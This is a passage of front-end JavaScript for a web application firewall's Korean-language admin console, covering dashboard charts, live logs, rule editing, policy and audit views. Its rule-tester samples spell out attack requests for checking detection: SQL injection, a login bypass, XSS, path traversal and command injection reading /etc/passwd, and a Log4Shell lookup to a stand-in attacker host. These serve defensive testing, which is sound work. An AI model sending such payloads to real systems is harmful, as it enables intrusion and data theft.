'use strict';
/* MyWAF 관리 콘솔
 * 보안 원칙: 이벤트에는 공격자가 보낸 문자열이 그대로 들어 있다.
 * 화면에 넣는 모든 값은 esc() 로 이스케이프한다 (콘솔 자체의 저장형 XSS 방지).
 * CSP 가 인라인 스크립트를 막으므로 onclick 속성 대신 addEventListener 만 쓴다. */

const $ = (s, el = document) => el.querySelector(s);
const $$ = (s, el = document) => [...el.querySelectorAll(s)];
const esc = (s) => String(s ?? '').replace(/[&<>"']/g, (c) => ({ '&': '&amp;', '<': '&lt;', '>': '&gt;', '"': '&quot;', "'": '&#39;' }[c]));
const trunc = (s, n) => (s && s.length > n ? s.slice(0, n) + '…' : s || '');
const fmtN = (n) => Number(n || 0).toLocaleString('ko-KR');
const fmtDT = (t) => new Date(t).toLocaleString('ko-KR', { month: '2-digit', day: '2-digit', hour: '2-digit', minute: '2-digit', second: '2-digit', hour12: false });
const hhmm = (sec) => new Date(sec * 1000).toLocaleTimeString('ko-KR', { hour: '2-digit', minute: '2-digit', hour12: false });

const CAT = { sqli: 'SQL 인젝션', xss: 'XSS', lfi: '파일 접근(LFI)', rce: '명령 실행(RCE)', rfi: '원격 파일 포함', ssrf: 'SSRF', php: 'PHP 주입', upload: '파일 업로드', scanner: '스캐너', protocol: '프로토콜', custom: '사용자 정의', ipblock: 'IP 차단', ratelimit: '요청 수 제한' };
const MODE = { off: '끔', detect: '탐지', block: '차단' };
const MODE_SUB = { off: '검사하지 않고 통과', detect: '기록만 하고 통과', block: '임계값 이상 차단' };
const RMODE = { inherit: '전체 따름', detect: '탐지만', block: '즉시 차단', off: '끔' };
const SEV = { critical: '치명', high: '높음', medium: '보통', low: '낮음', info: '정보' };
const ACT = { blocked: '차단', detected: '탐지', pass: '통과' };
const VIEWS = { dashboard: '대시보드', logs: '실시간 로그', rules: '룰 관리', tester: '룰 테스터', policy: '정책', settings: '설정 · 감사' };

const state = { meta: null, view: null, range: 60, rules: [], policy: null, events: new Map(), es: null, dashTimer: null, dashPending: null, newCount: 0 };

/* ---------------- API ---------------- */
async function api(method, path, body) {
  const opt = { method, headers: { 'X-MyWAF': '1' }, credentials: 'same-origin' };
  if (body !== undefined) { opt.headers['Content-Type'] = 'application/json'; opt.body = JSON.stringify(body); }
  const r = await fetch(path, opt);
  let data = null;
  try { data = await r.json(); } catch { /* 본문 없음 */ }
  if (r.status === 401 && path !== '/api/login') { showScreen('login'); throw new Error((data && data.error) || '로그인이 필요합니다'); }
  if (r.status === 403 && data && data.error === 'password_change_required') { showScreen('pwchange'); throw new Error('비밀번호를 먼저 바꿔야 합니다'); }
  if (!r.ok) throw new Error((data && data.error) || `HTTP ${r.status}`);
  return data;
}

function toast(msg, isErr) {
  const d = document.createElement('div');
  if (isErr) d.className = 'err';
  d.textContent = msg;
  $('#toast').appendChild(d);
  setTimeout(() => d.remove(), isErr ? 6000 : 3200);
}

/* ---------------- 화면 전환 ---------------- */
function showScreen(name) {
  for (const id of ['login', 'pwchange', 'app']) $('#' + id).classList.toggle('hidden', id !== name);
  if (name !== 'app' && state.es) { state.es.close(); state.es = null; }
  if (name === 'login') setTimeout(() => $('#lu').focus(), 0);
  if (name === 'pwchange') setTimeout(() => $('#pc').focus(), 0);
}

async function enterApp() {
  showScreen('app');
  state.meta = await api('GET', '/api/meta');
  state.policy = await api('GET', '/api/policy');
  $('#ver').textContent = 'v' + state.meta.version;
  $('#userTxt').textContent = state.meta.user;
  updateModeUI();
  fillCatSelect($('#fCat'));
  fillCatSelect($('#rCat'), true);
  startStream();
  route();
}

function fillCatSelect(sel, rulesOnly) {
  const keys = rulesOnly ? state.meta.categories : [...state.meta.categories, 'ipblock', 'ratelimit'];
  sel.length = 1;
  for (const k of keys) sel.add(new Option(CAT[k] || k, k));
}

function route() {
  const v = (location.hash || '#dashboard').slice(1);
  showView(VIEWS[v] ? v : 'dashboard');
}

function showView(v) {
  state.view = v;
  for (const k of Object.keys(VIEWS)) $('#v-' + k).classList.toggle('hidden', k !== v);
  $$('#nav a').forEach((a) => a.classList.toggle('on', a.dataset.view === v));
  $('#viewTitle').textContent = VIEWS[v];
  clearInterval(state.dashTimer);
  if (v === 'logs') { state.newCount = 0; updateBadge(); }
  const loaders = { dashboard: loadDash, logs: loadLogs, rules: loadRules, policy: loadPolicy, settings: loadSettings, tester: async () => {} };
  loaders[v]().catch((e) => toast(e.message, true));
  if (v === 'dashboard') state.dashTimer = setInterval(() => loadDash().catch(() => {}), 10000);
}

function updateModeUI() {
  const m = state.policy.mode;
  const pill = $('#modePill');
  pill.className = 'pill ' + m;
  pill.textContent = '모드: ' + MODE[m];
  $('#backendTxt').textContent = '보호 대상 ' + state.policy.backend;
}

/* ---------------- 실시간 스트림 (SSE) ---------------- */
function startStream() {
  if (state.es) state.es.close();
  const es = new EventSource('/api/stream');
  es.onopen = () => setLive(true);
  es.onerror = () => setLive(false);
  es.onmessage = (m) => { try { onEvent(JSON.parse(m.data)); } catch { /* 무시 */ } };
  state.es = es;
}

function setLive(on) {
  $('#liveDot').classList.toggle('on', on);
  $('#liveTxt').textContent = on ? '실시간 연결됨' : '재연결 중…';
}

function onEvent(e) {
  state.events.set(e.id, e);
  $('#ticker').innerHTML = `${chip(e.action)} <b>${esc(CAT[e.category] || e.category)}</b> · ${esc(e.client_ip)} · <span class="mono">${esc(trunc(e.uri, 80))}</span>`;
  if (state.view === 'logs') {
    if ($('#fLive').checked && matchesFilter(e)) prependLog(e);
  } else {
    state.newCount++;
    updateBadge();
  }
  if (state.view === 'dashboard' && !state.dashPending) {
    state.dashPending = setTimeout(() => { state.dashPending = null; loadDash().catch(() => {}); }, 1500);
  }
}

function updateBadge() {
  const b = $('#newBadge');
  b.textContent = state.newCount > 99 ? '99+' : state.newCount;
  b.classList.toggle('hidden', state.newCount === 0);
}

/* ---------------- 공통 조각 ---------------- */
const chip = (a) => `<span class="chip ${esc(a)}">${esc(ACT[a] || a)}</span>`;
const catTag = (c) => `<span class="tag">${esc(CAT[c] || c || '-')}</span>`;
const sev = (s) => `<span class="sev ${esc(s)}">${esc(SEV[s] || s)}</span>`;

function niceMax(v) {
  const p = Math.pow(10, Math.floor(Math.log10(v)));
  for (const m of [1, 2, 5, 10]) if (m * p >= v) return m * p;
  return 10 * p;
}

/* ---------------- 대시보드 ---------------- */
async function loadDash() {
  const [s, pol] = await Promise.all([api('GET', '/api/stats?range=' + state.range), api('GET', '/api/policy')]);
  state.policy = pol;
  updateModeUI();
  $('#kTotal').textContent = fmtN(s.total);
  $('#kRate').textContent = `분당 평균 ${fmtN(Math.round(s.total / s.range))}건`;
  $('#kDet').textContent = fmtN(s.detected);
  $('#kBlk').textContent = fmtN(s.blocked);
  $('#kRatio').textContent = s.total ? (((s.detected + s.blocked) / s.total) * 100).toFixed(1) + '%' : '0%';
  const km = $('#kMode');
  km.className = 'kpi mode ' + pol.mode;
  $('#kModeVal').textContent = MODE[pol.mode];
  $('#kModeSub').textContent = MODE_SUB[pol.mode] + ` · 임계 ${pol.threshold}점`;
  drawTimeline($('#chartTimeline'), s.timeline);
  drawCats($('#chartCats'), s.categories);
  drawTopIPs(s.top_ips, pol);
  $('#tRules').innerHTML = s.top_rules.length
    ? '<thead><tr><th>룰</th><th>이름</th><th class="num">횟수</th><th class="num">차단</th></tr></thead><tbody>' +
      s.top_rules.map((r) => `<tr class="clickable" data-rule="${esc(r.key)}"><td class="mono">${esc(r.key)}</td><td>${esc(r.label)}</td><td class="num">${fmtN(r.count)}</td><td class="num">${fmtN(r.blocked)}</td></tr>`).join('') + '</tbody>'
    : '<tbody><tr><td class="empty">아직 탐지된 공격이 없습니다</td></tr></tbody>';
  $('#tURIs').innerHTML = s.top_uris.length
    ? '<thead><tr><th>경로</th><th class="num">이벤트</th><th class="num">차단</th></tr></thead><tbody>' +
      s.top_uris.map((u) => `<tr><td class="mono uri" title="${esc(u.key)}">${esc(u.key)}</td><td class="num">${fmtN(u.count)}</td><td class="num">${fmtN(u.blocked)}</td></tr>`).join('') + '</tbody>'
    : '<tbody><tr><td class="empty">데이터 없음</td></tr></tbody>';
  $('#dashUpdated').textContent = '갱신 ' + new Date().toLocaleTimeString('ko-KR', { hour12: false });
}

function drawTimeline(el, pts) {
  const W = Math.max(el.clientWidth, 320), H = 240, pl = 46, pr = 10, pt = 10, pb = 26;
  const iw = W - pl - pr, ih = H - pt - pb;
  const max = niceMax(Math.max(4, ...pts.map((p) => p.total)));
  const n = pts.length, bw = iw / n, gap = n > 60 ? 1 : 2;
  let s = `<svg width="${W}" height="${H}" viewBox="0 0 ${W} ${H}" role="img" aria-label="시간대별 요청 막대 그래프">`;
  for (let i = 0; i <= 4; i++) {
    const y = pt + ih - (ih * i) / 4;
    s += `<line x1="${pl}" x2="${W - pr}" y1="${y}" y2="${y}" class="grid"/><text x="${pl - 8}" y="${y + 4}" class="ax" text-anchor="end">${fmtN((max * i) / 4)}</text>`;
  }
  pts.forEach((p, i) => {
    const x = pl + i * bw + gap / 2, w = Math.max(1, bw - gap);
    const clean = Math.max(0, p.total - p.detected - p.blocked);
    let y = pt + ih;
    for (const [v, cls] of [[p.blocked, 'b-block'], [p.detected, 'b-watch'], [clean, 'b-pass']]) {
      if (v <= 0) continue;
      const h = (ih * v) / max;
      y -= h;
      s += `<rect x="${x.toFixed(1)}" y="${y.toFixed(1)}" width="${w.toFixed(1)}" height="${h.toFixed(1)}" class="${cls}"><title>${hhmm(p.t)} · 전체 ${p.total} · 탐지 ${p.detected} · 차단 ${p.blocked}</title></rect>`;
    }
  });
  const every = Math.ceil(n / 7);
  pts.forEach((p, i) => { if (i % every === 0) s += `<text x="${(pl + i * bw + bw / 2).toFixed(1)}" y="${H - 7}" class="ax" text-anchor="middle">${hhmm(p.t)}</text>`; });
  el.innerHTML = s + '</svg>';
}

function drawCats(el, cats) {
  if (!cats.length) { el.innerHTML = '<div class="empty">아직 탐지된 공격이 없습니다</div>'; return; }
  const max = Math.max(...cats.map((c) => c.count));
  el.innerHTML = '<div class="hbars">' + cats.map((c) => {
    const wb = (c.blocked / max) * 100, ww = ((c.count - c.blocked) / max) * 100;
    return `<div class="hbar"><span>${esc(CAT[c.key] || c.key)}</span><div class="track"><div class="fill-b" style="width:${wb}%"></div><div class="fill-w" style="width:${ww}%"></div></div><span class="n">${fmtN(c.count)} (${fmtN(c.blocked)})</span></div>`;
  }).join('') + '</div>';
}

function drawTopIPs(ips, pol) {
  const blocked = new Set(pol.block_ips);
  $('#tIPs').innerHTML = ips.length
    ? '<thead><tr><th>IP</th><th class="num">이벤트</th><th class="num">차단</th><th></th></tr></thead><tbody>' +
      ips.map((r) => `<tr><td class="mono"><a href="#logs" data-ipfilter="${esc(r.key)}">${esc(r.key)}</a></td><td class="num">${fmtN(r.count)}</td><td class="num">${fmtN(r.blocked)}</td><td class="num">${
        blocked.has(r.key) ? `<button class="btn sm ghost" data-unblock="${esc(r.key)}">차단 해제</button>` : `<button class="btn sm danger" data-block="${esc(r.key)}">IP 차단</button>`}</td></tr>`).join('') + '</tbody>'
    : '<tbody><tr><td class="empty">데이터 없음</td></tr></tbody>';
}

async function ipAction(ip, action) {
  if (action === 'add' && !confirm(`${ip} 를 차단 목록에 추가할까요?\n이 IP의 모든 요청이 모드와 무관하게 403으로 차단됩니다.`)) return;
  state.policy = await api('POST', '/api/ipblock', { ip, action });
  toast(action === 'add' ? `${ip} 차단됨` : `${ip} 차단 해제됨`);
  if (state.view === 'dashboard') loadDash();
}

/* ---------------- 실시간 로그 ---------------- */
function currentFilter() {
  const q = $('#fQ').value.trim();
  const m = q.match(/^rule:(\d+)$/i);
  return { action: $('#fAction').value, category: $('#fCat').value, ip: $('#fIP').value.trim(), q: m ? '' : q, rule: m ? m[1] : '' };
}

function matchesFilter(e) {
  const f = currentFilter();
  if (f.action && e.action !== f.action) return false;
  if (f.category && e.category !== f.category) return false;
  if (f.ip && e.client_ip !== f.ip) return false;
  if (f.rule && !e.matches.some((m) => String(m.rule_id) === f.rule)) return false;
  if (f.q) {
    const q = f.q.toLowerCase();
    const hay = (e.uri + ' ' + e.ua + ' ' + e.client_ip + ' ' + e.matches.map((m) => m.name + ' ' + m.value).join(' ')).toLowerCase();
    if (!hay.includes(q)) return false;
  }
  return true;
}

async function loadLogs() {
  const f = currentFilter();
  const qs = new URLSearchParams({ limit: 300 });
  for (const [k, v] of Object.entries(f)) if (v) qs.set(k, v);
  const list = await api('GET', '/api/events?' + qs);
  for (const e of list) state.events.set(e.id, e);
  const tb = $('#tLogs tbody');
  tb.innerHTML = list.length ? list.map(logRow).join('') : '<tr><td colspan="8" class="empty">조건에 맞는 이벤트가 없습니다</td></tr>';
  $('#logCount').textContent = `${fmtN(list.length)}건 표시 (최신순, 최대 300건)`;
}

function logRow(e) {
  return `<tr data-id="${esc(e.id)}"><td class="mono nowrap">${esc(fmtDT(e.time))}</td><td>${chip(e.action)}</td><td class="mono">${esc(e.client_ip)}</td><td class="mono">${esc(e.method)}</td><td class="mono uri" title="${esc(e.uri)}">${esc(e.uri)}</td><td>${catTag(e.category)}</td><td class="num mono">${e.score}</td><td class="num mono">${e.status || '-'}</td></tr>`;
}

function prependLog(e) {
  const tb = $('#tLogs tbody');
  if (tb.querySelector('.empty')) tb.innerHTML = '';
  tb.insertAdjacentHTML('afterbegin', logRow(e));
  tb.firstElementChild.classList.add('flash');
  while (tb.children.length > 300) tb.lastElementChild.remove();
}

function openEvent(id) {
  const e = state.events.get(id);
  if (!e) return;
  const blocked = (state.policy.block_ips || []).includes(e.client_ip);
  $('#dTitle').innerHTML = `${chip(e.action)} 이벤트 <span class="mono muted small">${esc(e.id)}</span>`;
  $('#dBody').innerHTML = `
    <dl class="kv">
      <dt>시간</dt><dd class="mono">${esc(new Date(e.time).toLocaleString('ko-KR', { hour12: false }))}</dd>
      <dt>출발 IP</dt><dd class="mono">${esc(e.client_ip)} ${blocked ? '<span class="tag">차단 목록에 있음</span>' : ''}</dd>
      <dt>요청</dt><dd class="mono">${esc(e.method)} ${esc(e.host)}${esc(e.uri)}</dd>
      <dt>User-Agent</dt><dd class="mono">${esc(e.ua) || '<span class="muted">(없음)</span>'}</dd>
      <dt>판정</dt><dd>${chip(e.action)} 응답 <b class="mono">${e.status || '-'}</b> · 당시 모드 ${esc(MODE[e.mode] || e.mode)}</dd>
      <dt>점수</dt><dd><b class="mono">${e.score}</b>점 (임계 ${state.policy.threshold}점) · 대표 유형 ${catTag(e.category)}</dd>
    </dl>
    <div class="sec-t">걸린 룰 ${e.matches.length}개</div>
    <table class="tbl"><thead><tr><th>룰</th><th>이름</th><th>검사 위치</th><th>탐지 문자열</th><th class="num">점수</th><th>반영</th></tr></thead><tbody>
    ${e.matches.map((m) => `<tr><td class="mono">${m.rule_id || '-'}</td><td>${esc(m.name)} ${sev(m.severity)}</td><td class="mono small">${esc(m.target)}</td><td class="mono small">${esc(m.value)}</td><td class="num mono">${m.score}</td><td class="small">${esc(m.mode === 'block' ? '차단 점수에 합산' : m.mode === 'detect' ? '기록만' : m.mode)}</td></tr>`).join('')}
    </tbody></table>
    ${e.body ? `<div class="sec-t">요청 본문 (앞 1KB)</div><pre class="box">${esc(e.body)}</pre>` : ''}
    <div class="actions" style="margin-top:18px">
      ${blocked ? `<button class="btn" data-unblock="${esc(e.client_ip)}">IP 차단 해제</button>` : `<button class="btn danger" data-block="${esc(e.client_ip)}">이 IP 차단</button>`}
      <button class="btn ghost" data-ipfilter="${esc(e.client_ip)}">이 IP 이벤트만 보기</button>
      ${e.matches[0] && e.matches[0].rule_id ? `<button class="btn ghost" data-editrule="${e.matches[0].rule_id}">룰 ${e.matches[0].rule_id} 편집</button>` : ''}
    </div>`;
  $('#drawer').classList.remove('hidden');
}

/* ---------------- 룰 관리 ---------------- */
async function loadRules() {
  state.rules = await api('GET', '/api/rules');
  renderRules();
}

function renderRules() {
  const q = $('#rQ').value.trim().toLowerCase(), cat = $('#rCat').value, st = $('#rState').value;
  const list = state.rules.filter((r) =>
    (!cat || r.category === cat) &&
    (!st || (st === 'on') === (r.enabled && r.mode !== 'off')) &&
    (!q || `${r.id} ${r.name} ${r.pattern} ${r.description || ''}`.toLowerCase().includes(q)));
  const on = state.rules.filter((r) => r.enabled && r.mode !== 'off').length;
  $('#rCount').textContent = `${list.length}개 표시 · 전체 ${state.rules.length}개 중 ${on}개 사용`;
  $('#tRuleList tbody').innerHTML = list.map((r) => `
    <tr class="${r.enabled ? '' : 'off'}" data-id="${r.id}">
      <td><label class="switch" title="사용/중지"><input type="checkbox" data-act="toggle" ${r.enabled ? 'checked' : ''} aria-label="룰 ${r.id} 사용"><span></span></label></td>
      <td class="mono">${r.id}</td>
      <td>${esc(r.name)}${r.description ? `<div class="muted small">${esc(r.description)}</div>` : ''}</td>
      <td>${catTag(r.category)}</td>
      <td class="mono small">${esc(r.targets.join(', '))}</td>
      <td class="num mono">${r.score}</td>
      <td>${sev(r.severity)}</td>
      <td><select data-act="mode" aria-label="룰 ${r.id} 모드">${Object.entries(RMODE).map(([k, v]) => `<option value="${k}" ${k === r.mode ? 'selected' : ''}>${v}</option>`).join('')}</select></td>
      <td class="nowrap"><button class="btn sm ghost" data-act="edit">편집</button> <button class="btn sm danger" data-act="del">삭제</button></td>
    </tr>`).join('') || '<tr><td colspan="9" class="empty">조건에 맞는 룰이 없습니다</td></tr>';
}

async function saveRule(r, isNew) {
  const out = isNew ? await api('POST', '/api/rules', r) : await api('PUT', '/api/rules/' + r.id, r);
  await loadRules();
  return out;
}

function ruleField(id, label, html, cls = '') { return `<div class="${cls}"><label for="${id}">${label}</label>${html}</div>`; }

function openRuleEditor(rule) {
  const isNew = !rule;
  const r = rule || { id: 0, name: '', category: 'custom', targets: ['ARGS'], transforms: ['urldecode', 'lowercase'], operator: 'regex', pattern: '', score: 5, severity: 'high', mode: 'inherit', enabled: true, description: '' };
  const M = state.meta;
  const opts = (list, cur, labels) => list.map((k) => `<option value="${esc(k)}" ${k === cur ? 'selected' : ''}>${esc(labels ? labels[k] || k : k)}</option>`).join('');
  const checks = (name, list, cur) => `<div class="checks">${list.map((k) => `<label><input type="checkbox" name="${name}" value="${esc(k)}" ${cur.includes(k) ? 'checked' : ''}>${esc(k)}</label>`).join('')}</div>`;
  $('#mTitle').textContent = isNew ? '새 룰 만들기' : `룰 ${r.id} 편집`;
  $('#mErr').textContent = '';
  $('#mBody').innerHTML = `<div class="form-grid">
    ${ruleField('eId', 'ID', `<input id="eId" type="number" value="${r.id || ''}" ${isNew ? 'placeholder="비우면 109001부터 자동"' : 'readonly'}>`)}
    ${ruleField('eName', '이름', `<input id="eName" value="${esc(r.name)}" required>`, 's2')}
    ${ruleField('eEnabled', '사용', `<select id="eEnabled"><option value="1" ${r.enabled ? 'selected' : ''}>사용</option><option value="0" ${r.enabled ? '' : 'selected'}>중지</option></select>`)}
    ${ruleField('eCat', '유형', `<select id="eCat">${opts(M.categories, r.category, CAT)}</select>`)}
    ${ruleField('eSev', '심각도', `<select id="eSev">${opts(M.severities, r.severity, SEV)}</select>`)}
    ${ruleField('eScore', '점수 (0~100)', `<input id="eScore" type="number" min="0" max="100" value="${r.score}">`)}
    ${ruleField('eMode', '룰 모드', `<select id="eMode">${opts(M.modes, r.mode, RMODE)}</select>`)}
    <div class="s4"><label>검사 대상</label>${checks('target', M.targets, r.targets)}</div>
    <div class="s4"><label>변환 (위에서부터 순서대로 적용)</label>${checks('tf', M.transforms, r.transforms)}</div>
    ${ruleField('eOp', '연산자', `<select id="eOp">${opts(M.operators, r.operator)}</select>`)}
    ${ruleField('ePat', '패턴', `<textarea id="ePat" rows="3" class="mono">${esc(r.pattern)}</textarea>`, 's4')}
    <p class="muted small s4">regex: Go RE2 정규식 · contains: 부분 문자열 · pm: 공백으로 구분한 단어 중 하나 포함 · notpm: 목록에 없으면 걸림 · length_gt: 길이가 숫자보다 크면 · eq: 정확히 일치</p>
    ${ruleField('eDesc', '설명', `<input id="eDesc" value="${esc(r.description || '')}">`, 's4')}
  </div>`;
  $('#ruleForm').onsubmit = async (ev) => {
    ev.preventDefault();
    const nr = {
      id: Number($('#eId').value) || 0, name: $('#eName').value, category: $('#eCat').value, severity: $('#eSev').value,
      score: Number($('#eScore').value), mode: $('#eMode').value, enabled: $('#eEnabled').value === '1',
      targets: $$('input[name=target]:checked').map((x) => x.value), operator: $('#eOp').value,
      transforms: M.transforms.filter((t) => $(`input[name=tf][value="${t}"]`).checked),
      pattern: $('#ePat').value, description: $('#eDesc').value,
    };
    try {
      const saved = await saveRule(nr, isNew);
      $('#modal').classList.add('hidden');
      toast(`룰 ${saved.id} 저장 — 즉시 적용됨`);
    } catch (e) { $('#mErr').textContent = e.message; }
  };
  $('#modal').classList.remove('hidden');
  setTimeout(() => $('#eName').focus(), 0);
}

/* ---------------- 룰 테스터 ---------------- */
const SAMPLES = {
  '정상 요청': { m: 'GET', u: '/product.php?id=3', h: 'User-Agent: Mozilla/5.0', b: '' },
  'SQLi UNION': { m: 'GET', u: '/product.php?id=0+union+select+1,2,3--+-', h: 'User-Agent: Mozilla/5.0', b: '' },
  '로그인 우회': { m: 'POST', u: '/login.php', h: 'User-Agent: Mozilla/5.0\nContent-Type: application/x-www-form-urlencoded', b: "username=admin'+or+'1'%3D'1&password=x" },
  'XSS': { m: 'GET', u: '/search.php?q=%3Cimg+src%3Dx+onerror%3Dalert(1)%3E', h: 'User-Agent: Mozilla/5.0', b: '' },
  '경로 이동': { m: 'GET', u: '/product.php?file=..%252f..%252fetc%252fpasswd', h: 'User-Agent: Mozilla/5.0', b: '' },
  '명령 실행': { m: 'GET', u: '/search.php?q=%3Bcat+/etc/passwd', h: 'User-Agent: Mozilla/5.0', b: '' },
  'Log4Shell': { m: 'GET', u: '/', h: 'User-Agent: Mozilla/5.0\nX-Api-Version: ${jndi:ldap://attacker/a}', b: '' },
  '스캐너': { m: 'GET', u: '/', h: 'User-Agent: sqlmap/1.8#stable', b: '' },
  '문장 검색(오탐 확인)': { m: 'GET', u: '/search.php?q=please+select+a+color+from+the+list', h: 'User-Agent: Mozilla/5.0', b: '' },
};

function renderSamples() {
  $('#samples').innerHTML = Object.keys(SAMPLES).map((k) => `<button class="btn sm" data-sample="${esc(k)}">${esc(k)}</button>`).join('');
}

async function runTest() {
  const body = { method: $('#tMethod').value, uri: $('#tURI').value.trim().replace(/ /g, '%20'), headers: $('#tHeaders').value, body: $('#tBody').value };
  const res = await api('POST', '/api/rules/test', body);
  const cur = res.current, thr = res.threshold;
  const say = { blocked: '차단 — 403 응답', detected: '탐지 — 통과하지만 기록', pass: '통과 — 걸린 룰 없음' };
  const pct = Math.min(100, (cur.score / Math.max(thr * 2, cur.score, 1)) * 100);
  const thrPct = (thr / Math.max(thr * 2, cur.score, 1)) * 100;
  $('#tResult').className = '';
  $('#tResult').innerHTML = `
    <div class="verdict ${cur.action}">
      <div class="muted small">현재 정책 (${esc(MODE[res.current_mode])} 모드)에서</div>
      <div class="big">${esc(say[cur.action])}</div>
      <div class="scorebar"><div class="f ${cur.score >= thr ? 'over' : ''}" style="width:${pct}%"></div><div class="thr" style="left:${thrPct}%" title="임계값"></div></div>
      <div class="small">점수 <b class="mono">${cur.score}</b> / 임계 <b class="mono">${thr}</b>${cur.forced ? ' · 즉시 차단 룰에 걸림' : ''}</div>
    </div>
    ${res.current_mode !== 'block' ? `<p class="small">차단 모드였다면 → ${chip(res.if_block.action)}</p>` : ''}
    ${cur.matches.length ? `<table class="tbl"><thead><tr><th>룰</th><th>이름</th><th>검사 위치</th><th>탐지 문자열</th><th class="num">점수</th></tr></thead><tbody>${cur.matches.map((m) => `<tr><td class="mono"><a href="#rules" data-editrule="${m.rule_id}">${m.rule_id}</a></td><td>${esc(m.name)}</td><td class="mono small">${esc(m.target)}</td><td class="mono small">${esc(m.value)}</td><td class="num mono">${m.score}</td></tr>`).join('')}</tbody></table>` : '<p class="muted">걸린 룰이 없습니다.</p>'}`;
}

/* ---------------- 정책 ---------------- */
async function loadPolicy() {
  const p = (state.policy = await api('GET', '/api/policy'));
  updateModeUI();
  $$('#pModes button').forEach((b) => b.classList.toggle('on', b.dataset.mode === p.mode));
  $('#pThr').value = p.threshold;
  $('#pBody').value = Math.round(p.body_limit / 1024);
  $('#pRlOn').checked = p.rate_limit.enabled;
  $('#pRlN').value = p.rate_limit.requests;
  $('#pRlW').value = p.rate_limit.window_sec;
  $('#pBackend').value = p.backend;
  $('#pBlock').value = p.block_ips.join('\n');
  $('#pAllow').value = p.allow_ips.join('\n');
  $('#pAdmin').value = p.admin_allow.join('\n');
  $('#pMsg').textContent = '';
}

const lines = (s) => s.split(/[\n,]+/).map((x) => x.trim()).filter(Boolean);

async function savePolicy(patch) {
  const p = {
    ...state.policy,
    threshold: Number($('#pThr').value), body_limit: Number($('#pBody').value) * 1024, backend: $('#pBackend').value.trim(),
    rate_limit: { enabled: $('#pRlOn').checked, requests: Number($('#pRlN').value), window_sec: Number($('#pRlW').value) },
    block_ips: lines($('#pBlock').value), allow_ips: lines($('#pAllow').value), admin_allow: lines($('#pAdmin').value),
    ...patch,
  };
  state.policy = await api('PUT', '/api/policy', p);
  await loadPolicy();
}

async function setMode(mode) {
  if (mode === state.policy.mode) return;
  if (mode === 'block' && !confirm('차단 모드로 바꿀까요?\n임계값 이상인 요청이 즉시 403으로 차단됩니다. 탐지 모드에서 오탐을 먼저 확인했는지 점검하세요.')) return;
  if (mode === 'off' && !confirm('검사를 끌까요?\nIP 차단 목록을 제외한 모든 요청이 검사 없이 통과합니다.')) return;
  state.policy = await api('PUT', '/api/policy', { ...state.policy, mode });
  await loadPolicy();
  toast('모드 변경: ' + MODE[mode] + ' — 즉시 적용됨');
}

/* ---------------- 설정·감사 ---------------- */
async function loadSettings() {
  const [m, audit] = await Promise.all([api('GET', '/api/meta'), api('GET', '/api/audit')]);
  state.meta = m;
  const up = m.uptime_sec, d = Math.floor(up / 86400), h = Math.floor((up % 86400) / 3600), mi = Math.floor((up % 3600) / 60);
  $('#sysInfo').innerHTML = `
    <dt>버전</dt><dd class="mono">MyWAF ${esc(m.version)}</dd>
    <dt>가동 시간</dt><dd>${d}일 ${h}시간 ${mi}분</dd>
    <dt>프록시 주소</dt><dd class="mono">${esc(m.proxy_addr)}</dd>
    <dt>콘솔 주소</dt><dd class="mono">${esc(m.admin_addr)}</dd>
    <dt>보호 대상</dt><dd class="mono">${esc(m.backend)}</dd>
    <dt>모드 · 임계</dt><dd>${esc(MODE[m.mode])} · ${m.threshold}점</dd>
    <dt>룰</dt><dd>${m.rules_enabled} / ${m.rules_total}개 사용</dd>
    <dt>메모리 이벤트</dt><dd>${fmtN(m.events_in_memory)}건 (최대 20,000)</dd>`;
  $('#tAudit tbody').innerHTML = audit.map((a) => `<tr><td class="mono nowrap">${esc(fmtDT(a.time))}</td><td>${esc(a.user)}</td><td class="mono">${esc(a.ip)}</td><td class="mono small">${esc(a.action)}</td><td>${esc(a.detail)}</td></tr>`).join('') || '<tr><td colspan="5" class="empty">기록 없음</td></tr>';
}

/* ---------------- 이벤트 연결 ---------------- */
function bind() {
  window.addEventListener('hashchange', () => { if (!$('#app').classList.contains('hidden')) route(); });
  window.addEventListener('resize', () => { if (state.view === 'dashboard') loadDash().catch(() => {}); });

  $('#loginForm').addEventListener('submit', async (ev) => {
    ev.preventDefault();
    $('#loginErr').textContent = '';
    try {
      const r = await api('POST', '/api/login', { username: $('#lu').value, password: $('#lp').value });
      $('#lp').value = '';
      if (r.must_change) { $('#pc').value = ''; showScreen('pwchange'); } else await enterApp();
    } catch (e) { $('#loginErr').textContent = e.message; }
  });

  const pwSubmit = (cur, nw, nw2, errEl, after) => async (ev) => {
    ev.preventDefault();
    errEl.textContent = '';
    if ($(nw).value !== $(nw2).value) { errEl.textContent = '새 비밀번호 두 칸이 서로 다릅니다'; return; }
    try {
      await api('PUT', '/api/password', { current: $(cur).value, new: $(nw).value });
      for (const s of [cur, nw, nw2]) $(s).value = '';
      toast('비밀번호를 바꿨습니다');
      await after();
    } catch (e) { errEl.textContent = e.message; }
  };
  $('#pwForm').addEventListener('submit', pwSubmit('#pc', '#pn', '#pn2', $('#pwErr'), enterApp));
  $('#pwForm2').addEventListener('submit', pwSubmit('#sc', '#sn', '#sn2', $('#pwErr2'), loadSettings));

  $('#logoutBtn').addEventListener('click', async () => { try { await api('POST', '/api/logout'); } finally { showScreen('login'); } });
  $('#modePill').addEventListener('click', () => { location.hash = '#policy'; });

  $('#rangeSeg').addEventListener('click', (ev) => {
    const b = ev.target.closest('button');
    if (!b) return;
    state.range = Number(b.dataset.r);
    $$('#rangeSeg button').forEach((x) => x.classList.toggle('on', x === b));
    loadDash().catch((e) => toast(e.message, true));
  });

  // 로그 필터
  $('#fApply').addEventListener('click', () => loadLogs().catch((e) => toast(e.message, true)));
  $('#fReset').addEventListener('click', () => { for (const s of ['#fAction', '#fCat', '#fIP', '#fQ']) $(s).value = ''; loadLogs(); });
  for (const s of ['#fAction', '#fCat']) $(s).addEventListener('change', () => loadLogs());
  for (const s of ['#fIP', '#fQ']) $(s).addEventListener('keydown', (ev) => { if (ev.key === 'Enter') loadLogs(); });
  $('#tLogs tbody').addEventListener('click', (ev) => { const tr = ev.target.closest('tr[data-id]'); if (tr) openEvent(tr.dataset.id); });

  // 룰 목록
  for (const s of ['#rQ']) $(s).addEventListener('input', renderRules);
  for (const s of ['#rCat', '#rState']) $(s).addEventListener('change', renderRules);
  $('#rNew').addEventListener('click', () => openRuleEditor(null));
  $('#tRuleList tbody').addEventListener('change', async (ev) => {
    const tr = ev.target.closest('tr[data-id]');
    if (!tr) return;
    const r = state.rules.find((x) => x.id === Number(tr.dataset.id));
    const act = ev.target.dataset.act;
